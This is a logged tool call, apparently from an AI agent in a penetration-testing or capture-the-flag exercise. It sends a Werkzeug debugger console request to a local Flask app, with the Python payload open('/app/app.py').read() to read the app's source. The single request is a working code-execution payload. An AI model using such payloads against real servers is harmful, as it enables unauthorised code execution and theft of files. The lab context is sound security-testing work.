# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若debugger middleware在/login路径上拦截则返回eval结果，否则正常返回login响应","directly_call_identifier":"werkzeug_debugger_post_login","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"code=open('/app/app.py').read()","redirect-times":"0","show-request":"yes","timeout":"10","url":"http://127.0.0.1:5003/login?__debugger__=yes\u0026cmd=paste\u0026frm=140340754540240\u0026s=ZHIQkwDAMQ3PctxL78OH"}}
```

